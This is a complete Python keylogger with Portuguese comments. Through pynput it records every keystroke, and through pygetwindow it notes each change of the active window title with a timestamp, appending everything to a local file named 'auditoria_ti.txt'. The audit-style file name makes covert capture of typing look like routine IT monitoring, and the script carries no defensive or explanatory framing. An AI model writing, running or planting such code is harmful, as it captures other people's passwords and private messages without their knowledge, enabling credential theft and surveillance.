import pygetwindow as gw
from pynput.keyboard import Listener
import datetime

arquivo_log = "auditoria_ti.txt"
ultima_janela = ""

def ao_pressionar(tecla):
    global ultima_janela
    janela_atual = gw.getActiveWindowTitle()
    
    with open(arquivo_log, "a", encoding="utf-8") as f:
        # Se a pessoa mudou de programa, registra o nome da nova janela
        if janela_atual != ultima_janela:
            f.write(f"\n\n[ JANELA: {janela_atual} | HORA: {datetime.datetime.now()} ]\n")
            ultima_janela = janela_atual
        
        # Lógica de limpeza da tecla
        t = str(tecla).replace("'", "")
        if t == 'Key.space': t = ' '
        elif t == 'Key.enter': t = '\n'
        elif 'Key' in t: t = f' [{t}] '
        
        f.write(t)

with Listener(on_press=ao_pressionar) as monitor:
    monitor.join()